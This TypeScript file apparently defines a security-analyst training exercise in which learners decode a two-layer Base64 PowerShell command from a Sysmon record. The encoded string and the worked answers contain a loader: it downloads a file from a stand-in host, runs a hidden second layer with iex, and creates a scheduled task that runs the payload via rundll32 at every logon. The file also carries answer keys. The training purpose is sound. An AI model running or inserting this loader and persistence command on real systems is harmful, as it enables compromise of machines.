/**
 * encoding-encryption-hashing, signature exercise (room review wave 2):
 * "Decode What the Macro Ran". The learner decodes a real two-layer encoded PowerShell command
 * from a Sysmon Event ID 1 record: the outer -EncodedCommand layer is Base64 of UTF-16LE, the
 * inner layer is Base64 of UTF-8 decoded at run time. Replaces the toy "Hello, SOC!" decode
 * (enc-f1) and the recall question on why encoding defeats string rules (enc-q1).
 *
 * Sources: Microsoft Learn, about_PowerShell_exe (-EncodedCommand takes a Base64 string of
 * UTF-16LE text); Sysmon Event ID 1 field set (Microsoft Sysinternals); MITRE ATT&CK T1027
 * (Obfuscated Files or Information), T1105 (Ingress Tool Transfer), T1053.005 (Scheduled Task).
 */
import type { MissionTask } from "../types";

const OUTER = "aQB3AHIAIAAtAFUAcgBpACAAJwBoAHQAdABwADoALwAvAGMAZABuAC0AcwB5AG4AYwAuAHEAdQBhAHIAdABlAHIAbAB5AC0AbABlAGQAZwBlAHIALgBlAHgAYQBtAHAAbABlAC8AcQAzAC8AcgBlAHAAbwByAHQALgBkAGEAdAAnACAALQBPAHUAdABGAGkAbABlACAAIgAkAGUAbgB2ADoAUABVAEIATABJAEMAXABMAGkAYgByAGEAcgBpAGUAcwBcAHIAcAB0AC4AZABhAHQAIgAgAC0AVQBzAGUAQgBhAHMAaQBjAFAAYQByAHMAaQBuAGcAOwAgACQAcwA9ACcAYwAyAE4AbwBkAEcARgB6AGEAMwBNAGcATAAyAE4AeQBaAFcARgAwAFoAUwBBAHYAZABHADQAZwBJAGsAOQB1AFoAVQBSAHkAYQBYAFoAbABVADMAUgBoAGIAbQBSAGgAYgBHADkAdQBaAFYAVgB3AFoARwBGADAAWgBTADEAVABMAFQARQB0AE4AUwAwAHkATQBTADAAMABOAEQAYwB4AEkAaQBBAHYAZABIAEkAZwBJAG4ASgAxAGIAbQBSAHMAYgBEAE0AeQBMAG0AVgA0AFoAUwBCAEQATwBsAHgAVgBjADIAVgB5AGMAMQB4AFEAZABXAEoAcwBhAFcATgBjAFQARwBsAGkAYwBtAEYAeQBhAFcAVgB6AFgASABKAHcAZABDADUAawBZAFgAUQBzAFUAMwBSAGgAYwBuAFEAaQBJAEMAOQB6AFkAeQBCAHYAYgBtAHgAdgBaADIAOQB1AEkAQwA5AHkAYgBDAEIAbwBhAFcAZABvAFoAWABOADAASQBDADkAbQAnADsAIABpAGUAeAAgACgAWwBUAGUAeAB0AC4ARQBuAGMAbwBkAGkAbgBnAF0AOgA6AFUAVABGADgALgBHAGUAdABTAHQAcgBpAG4AZwAoAFsAQwBvAG4AdgBlAHIAdABdADoAOgBGAHIAbwBtAEIAYQBzAGUANgA0AFMAdAByAGkAbgBnACgAJABzACkAKQApAA==";

export const ENC_DECODE_MISSION: MissionTask = {
  type: "mission",
  id: "enc-dec1",
  heading: "Decode What the Spreadsheet Ran",
  mentor: "Tomas Reyes",
  story: "A finance laptop opened a commission spreadsheet, and seconds later Excel started a hidden PowerShell with a long -enc argument. The string rule saw nothing: no URL, no command name, just Base64. Tomas pushes the Sysmon record across. \"Nobody hid this from us, only from the rule. Decode it, both layers, and tell me what it fetched, where it put it and what it set up to run again.\"",
  objective: "Decode the two layers of the encoded command and report the download, the file written and the persistence it creates.",
  artifacts: [
    {
      id: "enc-dec1-sysmon", title: "Sysmon Event ID 1 (Process Create) on ACL-FIN-LT22", format: "mono",
      body: [
        "Process Create:",
        "RuleName: -",
        "UtcTime: 2026-04-21 13:47:22.418",
        "ProcessGuid: {6f1d2a4b-7c3e-6625-1a04-000000002b00}",
        "ProcessId: 7716",
        "Image: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        "FileVersion: 10.0.19041.3996 (WinBuild.160101.0800)",
        "Description: Windows PowerShell",
        "Product: Microsoft\u00ae Windows\u00ae Operating System",
        "Company: Microsoft Corporation",
        "OriginalFileName: PowerShell.EXE",
        `CommandLine: powershell.exe -NoP -W Hidden -enc ${OUTER}`,
        "CurrentDirectory: C:\\Users\\r.lindgren\\Documents\\",
        "User: ARCLIGHT\\r.lindgren",
        "LogonGuid: {6f1d2a4b-6a10-6625-2c1e-4e0000000000}",
        "LogonId: 0x4E1C2A",
        "TerminalSessionId: 1",
        "IntegrityLevel: Medium",
        "Hashes: SHA256=9785001B0DCF755EDDB8AF294A373C0B87B2498660F724E76C4D53F9C217C7A3",
        "ParentProcessGuid: {6f1d2a4b-7c31-6625-0f04-000000002b00}",
        "ParentProcessId: 6120",
        "ParentImage: C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE",
        "ParentCommandLine: \"C:\\Program Files\\Microsoft Office\\Root\\Office16\\EXCEL.EXE\" /e \"C:\\Users\\r.lindgren\\Downloads\\Q3_commission_review.xlsm\"",
        "ParentUser: ARCLIGHT\\r.lindgren",
      ].join("\n"),
    },
  ],
  steps: [
    {
      kind: "fields", id: "outer", xp: 20,
      prompt: "Layer 1.\n1. Copy the value after -enc in CommandLine.\n2. Decode it from Base64, then read the bytes as UTF-16LE text (the null byte after every letter is normal).\n3. Read the script: what it downloads, where it saves it, and how it handles the second Base64 string it carries.",
      artifactIds: ["enc-dec1-sysmon"],
      fields: [
        { id: "url", label: "URL it downloads from", format: "url", placeholder: "http://...", accept: ["http://cdn-sync.quarterly-ledger.example/q3/report.dat"], coach: "The download is the -Uri argument of iwr (Invoke-WebRequest). If your text looks like Chinese characters or has a dot between letters, you read the bytes with the wrong encoding." },
        { id: "file", label: "Full path of the file it writes ($env:PUBLIC is C:\\Users\\Public)", format: "text", placeholder: "C:\\...", accept: ["C:\\Users\\Public\\Libraries\\rpt.dat", "$env:PUBLIC\\Libraries\\rpt.dat", "re:^(c:\\\\users\\\\public|\\$env:public)\\\\libraries\\\\rpt\\.dat$"], coach: "The -OutFile argument. Expand the environment variable: $env:PUBLIC is C:\\Users\\Public." },
        {
          id: "inner", label: "The second Base64 string is turned into text with which encoding?", format: "choice",
          options: ["UTF-16LE, like the outer layer", "UTF-8", "Hex", "URL encoding"],
          accept: ["UTF-8"],
          coach: "Read the code after $s=: it names the encoding it uses to turn the bytes into a string. The outer -enc layer is always UTF-16LE; what the script does inside is up to the author.",
        },
      ],
      hint: "If every second byte is 00, you are reading UTF-16LE correctly. The inner string starts c2NodGFza3M.",
      where: "CommandLine, after -enc. Inside the decoded script: -Uri, -OutFile, and [Text.Encoding]::... in front of GetString.",
      worked: "Layer 1 decodes to: iwr -Uri 'http://cdn-sync.quarterly-ledger.example/q3/report.dat' -OutFile \"$env:PUBLIC\\Libraries\\rpt.dat\" -UseBasicParsing; $s='c2NodGFza3M...'; iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($s))). So: the URL above, C:\\Users\\Public\\Libraries\\rpt.dat, and the inner layer is UTF-8.",
      debrief: "The outer layer is the one PowerShell defines: Base64 of UTF-16LE. Anything inside is the author's choice, so read the code that decodes it and use the same encoding. A command that downloads, then runs a second hidden string with iex, is a loader: the second layer is where the intent is.",
    },
    {
      kind: "fields", id: "inner", xp: 20,
      prompt: "Layer 2.\n1. Take the string assigned to $s in layer 1.\n2. Decode it from Base64 and read it as UTF-8.\n3. Say what it creates and what that gives the attacker.",
      artifactIds: ["enc-dec1-sysmon"],
      fields: [
        { id: "name", label: "Name of the thing it creates (exactly as written)", format: "text", placeholder: "name", accept: ["OneDriveStandaloneUpdate-S-1-5-21-4471"], coach: "The /tn argument of schtasks is the task name. It imitates a real OneDrive task name." },
        {
          id: "purpose", label: "What does layer 2 do?", format: "choice",
          options: [
            "Creates a scheduled task that runs the downloaded file with rundll32 at every logon: persistence",
            "Deletes the downloaded file to remove evidence",
            "Uploads the downloaded file back to the attacker",
            "Turns off Microsoft Defender real-time protection",
          ],
          accept: ["Creates a scheduled task that runs the downloaded file with rundll32 at every logon: persistence"],
          coach: "Read the switches: /tn is the name, /tr what runs, /sc when.",
        },
      ],
      hint: "Layer 2 is a single schtasks command.",
      where: "The $s string from layer 1, Base64 then UTF-8.",
      worked: "Layer 2 decodes to: schtasks /create /tn \"OneDriveStandaloneUpdate-S-1-5-21-4471\" /tr \"rundll32.exe C:\\Users\\Public\\Libraries\\rpt.dat,Start\" /sc onlogon /rl highest /f. A scheduled task named like a OneDrive updater runs the downloaded DLL at every logon: persistence (ATT&CK T1053.005).",
      debrief: "Two layers of Base64 hid a download (T1105) and a scheduled task (T1053.005) from a string-matching rule. Decoding needed no key, only the right encoding at each layer. Your next pivots: the URL and file path across other hosts, and the task name in scheduled-task events (Security 4698).",
    },
  ],
};
